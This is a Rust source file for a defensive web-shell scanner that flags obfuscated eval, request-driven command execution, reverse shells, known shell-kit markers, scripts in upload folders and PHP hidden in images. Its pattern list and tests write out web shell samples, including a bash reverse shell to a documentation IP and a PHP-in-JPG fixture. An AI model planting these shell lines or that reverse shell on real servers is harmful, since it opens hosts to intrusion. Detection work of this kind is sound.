//! `webshell-scan`: find web shells on disk under a web root.
//!
//! Flags a file when it holds code a web shell needs (running a request
//! parameter as code or as a shell command, an obfuscated eval, a reverse
//! shell, a known shell kit's marker), when it is a script inside an upload
//! directory, or when an image file holds PHP. Content is lower-cased and
//! whitespace next to punctuation is dropped (`eval (` reads as `eval(`),
//! so spacing tricks don't hide it.
//!
//! Report only: files are never changed. It prints the commands a person
//! can run after reviewing them.

use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};

use anyhow::Result;
use serde::Serialize;
use walkdir::WalkDir;

use crate::notify;
use crate::webwatch::{DEFAULT_UPLOAD_DIRS, SCRIPT_EXTS, dir_pattern};

/// Read at most this much of a file.
const MAX_BYTES: u64 = 4 * 1024 * 1024;

/// `(pattern, what it means)`. Patterns are lower-case with no whitespace.
/// One starting with a letter must not follow a letter, digit or `_`, so
/// `curl_exec($_` isn't read as `exec($_`.
const PATTERNS: &[(&str, &str)] = &[
    ("eval(base64_decode(", "obfuscated eval"),
    ("eval(gzinflate(", "obfuscated eval"),
    ("eval(gzuncompress(", "obfuscated eval"),
    ("eval(gzdecode(", "obfuscated eval"),
    ("eval(str_rot13(", "obfuscated eval"),
    ("eval(hex2bin(", "obfuscated eval"),
    ("eval($_", "runs request input as code"),
    ("assert($_", "runs request input as code"),
    ("eval(stripslashes($_", "runs request input as code"),
    ("create_function('',$_", "runs request input as code"),
    ("system($_", "runs request input as a command"),
    ("shell_exec($_", "runs request input as a command"),
    ("passthru($_", "runs request input as a command"),
    ("exec($_", "runs request input as a command"),
    ("popen($_", "runs request input as a command"),
    ("proc_open($_", "runs request input as a command"),
    ("pcntl_exec($_", "runs request input as a command"),
    ("]($_post", "calls a function named by the request"),
    ("]($_get", "calls a function named by the request"),
    ("]($_request", "calls a function named by the request"),
    ("]($_cookie", "calls a function named by the request"),
    (
        "runtime.getruntime().exec(request.getparameter(",
        "runs request input as a command (JSP)",
    ),
    (
        "process.start(request",
        "runs request input as a command (ASP.NET)",
    ),
    ("eval(request(", "runs request input as code (ASP)"),
    ("execute(request(", "runs request input as code (ASP)"),
    ("bash-i>&/dev/tcp/", "reverse shell"),
    ("sh-i>&/dev/tcp/", "reverse shell"),
    ("/bin/sh-i", "reverse shell"),
    ("c99shell", "known web shell kit"),
    ("r57shell", "known web shell kit"),
    ("b374k", "known web shell kit"),
    ("filesman", "known web shell kit (WSO)"),
    ("indoxploit", "known web shell kit"),
];

const IMAGE_EXTS: &[&str] = &["jpg", "jpeg", "png", "gif", "webp", "bmp", "ico", "svg"];

#[derive(Serialize, Debug, PartialEq)]
pub struct Finding {
    pub path: String,
    pub reasons: Vec<String>,
}

fn ext_of(p: &Path) -> String {
    p.extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_lowercase()
}

fn is_word(c: char) -> bool {
    c.is_alphanumeric() || c == '_'
}

/// Lower-cased; a whitespace run kept as one space only between two word
/// characters (`<?php eval` stays two words), dropped elsewhere.
fn compact(bytes: &[u8]) -> String {
    let text = String::from_utf8_lossy(bytes).to_lowercase();
    let mut out = String::with_capacity(text.len());
    let mut pending_space = false;
    for c in text.chars() {
        if c.is_whitespace() {
            pending_space = true;
            continue;
        }
        if pending_space && out.chars().next_back().is_some_and(is_word) && is_word(c) {
            out.push(' ');
        }
        pending_space = false;
        out.push(c);
    }
    out
}

fn matches(hay: &str, pat: &str) -> bool {
    let needs_boundary = pat.starts_with(|c: char| c.is_ascii_alphabetic());
    hay.match_indices(pat)
        .any(|(i, _)| !needs_boundary || hay[..i].chars().next_back().is_none_or(|c| !is_word(c)))
}

/// Why `content` of a file looks like a web shell, if it does. `path` is
/// relative to the scanned root (`/uploads/x.php`), so where the root itself
/// lives doesn't count.
pub fn inspect(path: &Path, content: &[u8], upload_dirs: &[String]) -> Vec<String> {
    let ext = ext_of(path);
    let mut reasons = Vec::new();
    let shown = path.display().to_string().replace('\\', "/").to_lowercase();
    if SCRIPT_EXTS.contains(&ext.as_str()) && upload_dirs.iter().any(|d| shown.contains(d.as_str()))
    {
        reasons.push("script in an upload directory".to_string());
    }
    let c = compact(content);
    if IMAGE_EXTS.contains(&ext.as_str()) && c.contains("<?php") {
        reasons.push("PHP code inside an image file".to_string());
    }
    for (pat, why) in PATTERNS {
        if matches(&c, pat) {
            let r = format!("{why}: {pat}");
            if !reasons.contains(&r) {
                reasons.push(r);
            }
        }
    }
    reasons
}

fn scannable(ext: &str) -> bool {
    SCRIPT_EXTS.contains(&ext)
        || IMAGE_EXTS.contains(&ext)
        || matches!(ext, "inc" | "sh" | "py" | "htaccess" | "user.ini")
}

/// Every flagged file under `roots`, and the paths that couldn't be read.
pub fn scan(roots: &[PathBuf], upload_dirs: &[String]) -> (Vec<Finding>, Vec<String>) {
    let mut found = Vec::new();
    let mut unreadable = Vec::new();
    for root in roots {
        for e in WalkDir::new(root).follow_links(false) {
            let e =
                match e {
                    Ok(e) => e,
                    Err(err) => {
                        unreadable.push(err.path().map_or_else(
                            || root.display().to_string(),
                            |p| p.display().to_string(),
                        ));
                        continue;
                    }
                };
            if !e.file_type().is_file() {
                continue;
            }
            let p = e.path();
            let name = p.file_name().and_then(|n| n.to_str()).unwrap_or("");
            // .htaccess and .user.ini can make other files executable.
            let ext = if name == ".htaccess" || name == ".user.ini" {
                name.trim_start_matches('.').to_string()
            } else {
                ext_of(p)
            };
            if !scannable(&ext) {
                continue;
            }
            let mut buf = Vec::new();
            match fs::File::open(p).and_then(|f| f.take(MAX_BYTES).read_to_end(&mut buf)) {
                Ok(_) => {}
                Err(_) => {
                    unreadable.push(p.display().to_string());
                    continue;
                }
            }
            let rel = Path::new("/").join(p.strip_prefix(root).unwrap_or(p));
            let mut reasons = inspect(&rel, &buf, upload_dirs);
            if ext == "htaccess" || ext == "user.ini" {
                let c = compact(&buf);
                if c.contains("addtype") && c.contains("php")
                    || c.contains("sethandler") && c.contains("php")
                    || c.contains("auto_prepend_file")
                    || c.contains("auto_append_file")
                {
                    reasons.push("makes other files run as PHP".to_string());
                }
            }
            if !reasons.is_empty() {
                found.push(Finding {
                    path: p.display().to_string(),
                    reasons,
                });
            }
        }
    }
    (found, unreadable)
}

pub fn run(
    paths: &[PathBuf],
    upload_dirs: &[String],
    json: bool,
    webhook: Option<&str>,
) -> Result<u8> {
    if let Some(u) = webhook {
        notify::validate(u)?;
    }
    let dirs: Vec<String> = if upload_dirs.is_empty() {
        DEFAULT_UPLOAD_DIRS.iter().map(|s| s.to_string()).collect()
    } else {
        upload_dirs.iter().map(|d| dir_pattern(d)).collect()
    };
    let (found, unreadable) = scan(paths, &dirs);
    if json {
        println!("{}", serde_json::to_string_pretty(&found)?);
    } else if found.is_empty() {
        println!("no web shell found");
    } else {
        for f in &found {
            println!("WEBSHELL  {}", f.path);
            for r in &f.reasons {
                println!("    {r}");
            }
        }
        println!(
            "\nReview each file. To stop one running while you investigate (not run by redguard):"
        );
        for f in found.iter().take(10) {
            println!("  sudo chmod 000 '{}'", f.path.replace('\'', "'\\''"));
        }
        println!(
            "Then find who requested it: grep the access log for its path, and ban with `redguard ban`."
        );
    }
    for f in &found {
        notify::send(
            webhook,
            "webshell-scan",
            "critical",
            &f.path,
            &f.reasons.join("; "),
            false,
            false,
        );
    }
    for u in &unreadable {
        eprintln!("unreadable: {u}");
    }
    Ok(u8::from(!found.is_empty()))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn dirs() -> Vec<String> {
        DEFAULT_UPLOAD_DIRS.iter().map(|s| s.to_string()).collect()
    }

    fn why(path: &str, content: &str) -> Vec<String> {
        inspect(Path::new(path), content.as_bytes(), &dirs())
    }

    #[test]
    fn flags_shell_code() {
        assert!(why("/w/a.php", "<?php @eval( $_POST['x'] ); ?>")[0].contains("as code"));
        assert!(
            why("/w/a.php", "<?php eval (base64_decode ('ZWNobyAx'));")[0].contains("obfuscated")
        );
        assert!(why("/w/a.php", "<?php $_GET['f']($_GET['c']);")[0].contains("named by"));
        assert!(why("/w/a.php", "<?php echo `id`; system($_REQUEST['c']);")[0].contains("command"));
        assert!(
            why(
                "/w/x.jsp",
                "Runtime.getRuntime().exec(request.getParameter(\"c\"))"
            )[0]
            .contains("JSP")
        );
        assert!(why("/w/a.sh", "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1")[0].contains("reverse"));
        assert!(why("/w/a.php", "<!-- FilesMan -->")[0].contains("WSO"));
    }

    #[test]
    fn flags_by_place_and_type() {
        assert_eq!(
            why("/var/www/wp-content/uploads/2026/x.php", "<?php echo 1;"),
            vec!["script in an upload directory"]
        );
        assert_eq!(
            why(
                "/var/www/uploads/cat.jpg",
                "\u{ff}\u{d8}<?php system('id');"
            ),
            vec!["PHP code inside an image file"]
        );
    }

    #[test]
    fn leaves_normal_code_alone() {
        for (p, c) in [
            (
                "/w/a.php",
                "<?php $r = curl_exec($_ch); echo htmlspecialchars($_GET['q']);",
            ),
            ("/w/a.php", "<?php $x = myexec($_POST); // not exec"),
            (
                "/w/a.php",
                "<?php move_uploaded_file($_FILES['f']['tmp_name'], $dest);",
            ),
            (
                "/w/plugins/x/assets/ajax.php",
                "<?php echo json_encode($data);",
            ),
            (
                "/w/uploads/photo.jpg",
                "\u{ff}\u{d8}\u{ff}\u{e0}JFIF binary",
            ),
        ] {
            assert_eq!(why(p, c), Vec::<String>::new(), "{p}: {c}");
        }
    }

    #[test]
    fn scans_a_tree() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("www");
        let up = root.join("uploads");
        fs::create_dir_all(&up).unwrap();
        fs::write(root.join("index.php"), "<?php echo 'hi';").unwrap();
        fs::write(up.join("x.php"), "<?php eval($_POST[1]);").unwrap();
        fs::write(up.join(".htaccess"), "AddType application/x-httpd-php .jpg").unwrap();
        fs::write(up.join("ok.png"), "\u{89}PNG").unwrap();
        let (found, unreadable) = scan(&[root], &dirs());
        assert!(unreadable.is_empty());
        let names: Vec<String> = found
            .iter()
            .map(|f| {
                Path::new(&f.path)
                    .file_name()
                    .unwrap()
                    .to_string_lossy()
                    .into_owned()
            })
            .collect();
        assert_eq!(names.len(), 2, "{found:?}");
        assert!(names.contains(&"x.php".to_string()));
        assert!(names.contains(&".htaccess".to_string()));
        let x = found.iter().find(|f| f.path.ends_with("x.php")).unwrap();
        assert_eq!(x.reasons.len(), 2, "place and code: {:?}", x.reasons);
    }
}
